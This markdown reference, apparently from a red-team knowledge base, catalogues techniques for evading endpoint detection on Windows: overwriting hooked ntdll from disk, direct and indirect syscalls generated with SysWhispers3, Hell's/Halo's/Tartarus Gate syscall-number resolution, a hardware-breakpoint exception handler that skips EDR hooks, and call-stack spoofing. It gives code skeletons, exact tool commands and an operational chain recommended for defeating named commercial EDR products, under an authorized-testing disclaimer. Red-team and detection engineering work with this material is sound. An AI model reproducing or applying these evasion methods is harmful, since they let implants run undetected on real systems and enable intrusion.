# Unhook / Direct / Indirect Syscall Techniques List

> Authorized red team / adversary emulation / testing of your own products only; prohibited against unauthorized targets.

This document summarizes mainstream current techniques for "bypassing user-mode hooks", from the classic unhook to the latest hardware breakpoint Blindside.
All techniques are mapped to MITRE ATT&CK T1562.001 / T1027 / T1055, to facilitate reporting.

## 1. Peruns Fart / Fresh Ntdll from disk

### Principle

All EDR hooks live in **the ntdll.dll in the current process's memory**. The `C:\Windows\System32\ntdll.dll` on disk is clean.
So simply remapping the on-disk ntdll into the current process and overwriting the in-memory `.text` section erases the hooks.

```text
当前进程 ntdll.dll (RWX)
  ┌─────────────────────────┐
  │ .text (含 EDR hook jmp) │ ◄── 用磁盘干净 .text 覆盖
  └─────────────────────────┘
        ▲
        │ NtMapViewOfSection(disk_ntdll)
        │
  磁盘 C:\Windows\System32\ntdll.dll  ← 干净
```

### Implementation Notes

```c
// 步骤：
// 1. CreateFileW("\\Device\\HarddiskVolumeX\\Windows\\System32\\ntdll.dll")  // 用原生路径绕监控
// 2. NtCreateSection (SEC_IMAGE)
// 3. NtMapViewOfSection 到一个新地址
// 4. 找新地址 .text 段
// 5. NtProtectVirtualMemory 把当前 ntdll .text 改 RW
// 6. memcpy 覆盖
// 7. NtProtectVirtualMemory 还原为 RX
```

### Cautions

- `NtProtectVirtualMemory` itself may be hooked -> a chained problem. Solution: first call `NtProtectVirtualMemory` via a **direct syscall**
- Modern EDRs already monitor `NtProtectVirtualMemory` writes to ntdll memory and must be combined with an ETW patch
- Peruns Fart leaves `KERNEL_MODULE_LOAD` and `PROTECTVM` events under ETW-TI - ETW must be suppressed first

## 2. Direct Syscall

### Principle

Do not call ntdll export functions; write your own syscall stub:

```asm
NtAllocateVirtualMemory:
    mov r10, rcx
    mov eax, 0x18      ; SSN (Win11 24H2 上的值，每个版本不同)
    syscall
    ret
```

The `syscall` instruction jumps directly from user mode to the kernel SSDT, skipping any user-mode hook.

### Using SysWhispers3

```powershell
git clone https://github.com/klezVirus/SysWhispers3
cd SysWhispers3
python3 syswhispers.py --preset all --action edit -o syscalls
```

Output:

```text
syscalls.h    - 函数声明
syscalls.c    - C 胶水代码
syscalls.asm  - MASM 汇编 stub
syscallsstubs.std.x64.asm  - 标准直接 syscall
```

In Visual Studio:

```text
1. 把 .asm 加入项目，启用 MASM (Custom Build Tool)
2. include syscalls.h
3. 调用 Sw3NtAllocateVirtualMemory(...) 替换原 NtAllocateVirtualMemory
```

### Minimal Direct Syscall to NtCreateFile (C code skeleton)

```c
// syscalls.asm（节选）
// Sw3NtCreateFile PROC
//     mov [rsp +8], rcx
//     mov [rsp+16], rdx
//     mov [rsp+24], r8
//     mov [rsp+32], r9
//     sub rsp, 28h
//     mov ecx, 0x55           ; function hash (动态解析 SSN)
//     call Sw3GetSyscallNumber
//     add rsp, 28h
//     mov rcx, [rsp+8]
//     mov rdx, [rsp+16]
//     mov r8,  [rsp+24]
//     mov r9,  [rsp+32]
//     mov r10, rcx
//     syscall
//     ret
// Sw3NtCreateFile ENDP

#include <windows.h>
#include "syscalls.h"

int main(void) {
    HANDLE hFile = NULL;
    OBJECT_ATTRIBUTES oa;
    UNICODE_STRING uName;
    IO_STATUS_BLOCK iosb;
    WCHAR path[] = L"\\??\\C:\\Windows\\Temp\\edr_test.bin";

    uName.Buffer = path;
    uName.Length = (USHORT)(wcslen(path) * sizeof(WCHAR));
    uName.MaximumLength = uName.Length + sizeof(WCHAR);

    InitializeObjectAttributes(&oa, &uName, OBJ_CASE_INSENSITIVE, NULL, NULL);

    NTSTATUS st = Sw3NtCreateFile(
        &hFile,
        FILE_GENERIC_WRITE,
        &oa,
        &iosb,
        NULL,
        FILE_ATTRIBUTE_NORMAL,
        0,
        FILE_OVERWRITE_IF,
        FILE_SYNCHRONOUS_IO_NONALERT,
        NULL,
        0
    );

    if (st >= 0) {
        // 写一些字节略
        Sw3NtClose(hFile);
        return 0;
    }
    return (int)st;
}
```

### Drawbacks

- The syscall instruction resides in the implant's own `.text` section (not inside ntdll) -> kernel-mode telemetry easily spot this as a "syscall from a non-ntdll address"
- This is why indirect syscalls exist

## 3. Indirect Syscall

### Principle

The syscall instruction still comes from ntdll.dll (a legitimate address); we merely control the SSN and the return address ourselves:

```text
implant 代码：
    mov r10, rcx
    mov eax, <SSN>
    jmp [<ntdll 中某个 syscall;ret gadget 的地址>]   ; 不是 syscall 在 implant 里
```

The gadget jumped to is usually the two-byte `syscall; ret` sequence at the end of an `Nt*` function.
The kernel-mode ETW provider sees RIP inside ntdll, matching legitimate behavior patterns.

### SysWhispers3 Indirect Mode

```powershell
python3 syswhispers.py --preset all --action edit --mode jumper -o syscalls
# --mode jumper            => indirect syscall
# --mode jumper_randomized => 随机化 jmp 目标减少签名
```

Generated stub:

```asm
Sw3NtAllocateVirtualMemory PROC
    mov [rsp+8], rcx
    ...
    mov ecx, 0x18                  ; function hash
    call Sw3GetSyscallNumber       ; 返回 SSN -> eax
    call Sw3GetSyscallAddress      ; 返回 ntdll 中 syscall;ret 地址 -> rbx
    ...
    mov r10, rcx
    jmp rbx                        ; 跳到 ntdll 内合法 syscall 指令
Sw3NtAllocateVirtualMemory ENDP
```

## 4. Hell's Gate / Halo's Gate / Tartarus Gate

The evolution of the three approaches to "dynamic SSN resolution".

### Hell's Gate

- Assumes ntdll is not hooked
- At implant startup, walk ntdll's `Nt*` exports and extract the SSN from the first 4 bytes `mov eax, <SSN>`
- Advantage: no hardcoded SSN, works across Windows versions
- Drawback: if ntdll is already hooked (first byte becomes a jmp), extraction fails

### Halo's Gate

- Fixes Hell's Gate's hook problem
- If a function is found to be hooked (not a standard prologue), **scan forward / backward over +/- N functions**
- Exploiting the fact that `Nt*` function SSNs in ntdll increase consecutively, infer the hooked function's SSN from its neighbors

```text
正常情况：
  NtAllocateVirtualMemory  SSN = 0x18
  NtQueryInformationProcess SSN = 0x19
  NtProtectVirtualMemory    SSN = 0x50

如果 NtAllocateVirtualMemory 被 hook 看不到 SSN，看邻居：
  上一个未 hook 的导出 SSN = 0x17
  下一个未 hook 的导出 SSN = 0x19
  → NtAllocateVirtualMemory SSN = 0x18
```

### Tartarus Gate

- Further handles advanced hooks where **the SSN was changed but the syscall instruction was retained**
- Simultaneously validates the SSN and the syscall;ret gadget address
- The combination of the three provides the most stable foundation for indirect syscalls

### Reference Implementation Locations (after a self-bootstrapped git clone)

```text
Hell's Gate:    am0nsec/HellsGate
Halo's Gate:    am0nsec/HellsGate (含 fallback 逻辑) / SafeBreach-Labs/HalosGate-PoC
Tartarus Gate:  trickster0/TartarusGate
SysWhispers3:   集成了三者
```

## 5. Hardware Breakpoint Blindside

### Principle

Use the debug registers `DR0-DR3` to set hardware breakpoints at the entry of the EDR hook trampoline;
Set a VEH (Vectored Exception Handler) so that, when the breakpoint fires, RIP is **changed directly to just past the hook trampoline**,
skipping the EDR's detection code and landing on ntdll's real syscall section.

### Advantages

- No need to write ntdll memory (no `NtProtectVirtualMemory` alert)
- No need to unhook (the hook remains, just bypassed)
- ETW-TI cannot see memory modifications

### Implementation Skeleton

```c
// 1. AddVectoredExceptionHandler
// 2. 在每个被 hook 函数入口设 DR0..DR3 (最多 4 个，配合 single-step rotate)
// 3. SetThreadContext(thread, &ctx) 写 DRx
// 4. 当 EDR hook trampoline 触发硬件断点 -> VEH 接管
// 5. VEH 把 EXCEPTION_POINTERS->ContextRecord->Rip 改到 ntdll 的合法 syscall;ret
// 6. ContinueExecution

LONG CALLBACK Blindside(EXCEPTION_POINTERS* ep) {
    if (ep->ExceptionRecord->ExceptionCode == EXCEPTION_SINGLE_STEP) {
        DWORD64 rip = ep->ContextRecord->Rip;
        if (rip == g_hookedNtAllocVM) {
            // SSN 已经在 eax；R10 = RCX；跳到 ntdll 的 syscall;ret
            ep->ContextRecord->Rip = (DWORD64)g_syscallGadget;
            return EXCEPTION_CONTINUE_EXECUTION;
        }
    }
    return EXCEPTION_CONTINUE_SEARCH;
}
```

### Limitations

- Each thread has its own DRx -> set them separately for multiple threads
- Some EDRs already hook `NtSetContextThread` / `NtGetContextThread`; these techniques must be used first to bypass them
- Win11 22H2+ introduced HVCI / some anti-debugging mitigations that may interfere

## 6. Call Stack Spoofing

### Problem

Modern EDRs call `RtlCaptureStackBackTrace` at kernel entry points of syscalls such as `NtAllocateVirtualMemory` / `NtCreateThreadEx`,
obtaining the full call stack and reporting it. The implant's stack will show **non-image-backed memory** frames -> high-confidence alert.

### Approach A: CallStackSpoofer (William Burgess)

Implementation idea:

1. Before the syscall, swap the current thread's stack -> a forged legitimate stack
2. Fill the forged stack frames with a fully legitimate return chain such as `kernel32!BaseThreadInitThunk -> ntdll!RtlUserThreadStart`
3. After the syscall returns, swap back to the real stack

### Approach B: SilentMoonwalk

More aggressive, using a desynchronized stack:

```text
执行流程：
  implant 代码  →  自定义 trampoline (修改 RSP / RBP / 栈内容)
                ↓
                syscall (RtlCaptureStackBackTrace 看到伪造栈)
                ↓
                trampoline 还原 → 继续 implant 代码
```

The key is unwinding: make `RtlVirtualUnwind` walk into the forged `RUNTIME_FUNCTION` / `UNWIND_INFO` chain.

### Practical OPSEC Recommendations

- Call stack spoof + indirect syscall + ETW patch is currently a relatively stable combination against CrowdStrike / SentinelOne
- Spoofing is also required during the sleep phase; spoofing only during execution is insufficient (EDRs sample periodically)

## 7. Technique Selection Comparison Table

| Technique | Counters | Complexity | Current effectiveness | ATT&CK |
|------|------|--------|------------|--------|
| Peruns Fart | User-mode hooks | Low | Medium (easily caught by ETW) | T1562.001 |
| Direct syscall (SysWhispers) | User-mode hooks | Low | Low-Medium (kernel sees RIP in the implant) | T1106 / T1562.001 |
| Indirect syscall (jumper) | User-mode hooks + kernel RIP detection | Medium | Medium-High | T1106 |
| Hell's / Halo's / Tartarus | SSN resolution | Medium | High (infrastructure) | T1027 |
| HWBP Blindside | Hooks + no write operations | High | High | T1562.001 |
| CallStackSpoofer / SilentMoonwalk | Call stack telemetry | High | High | T1564 |

Recommended practical chain: **Halo's Gate + indirect syscall + CallStackSpoofer + ETW patch**.

## References

- SysWhispers3: <https://github.com/klezVirus/SysWhispers3>
- Hell's Gate / Halo's Gate POC: <https://github.com/am0nsec/HellsGate>, <https://github.com/SafeBreach-Labs/HalosGate-PoC>
- Tartarus Gate: <https://github.com/trickster0/TartarusGate>
- CallStackSpoofer: <https://github.com/WithSecureLabs/CallStackSpoofer>
- SilentMoonwalk: <https://github.com/klezVirus/SilentMoonwalk>
- Blindside (hardware breakpoint): <https://www.cyberark.com/resources/threat-research-blog/blindside-a-new-technique-for-edr-evasion-with-hardware-breakpoints>
- MITRE T1562.001: <https://attack.mitre.org/techniques/T1562/001/>

## Routing Callback

Unhooking is only half of the bypass; the other half is telemetry blinding: proceed to `references/telemetry-blinding.md`.
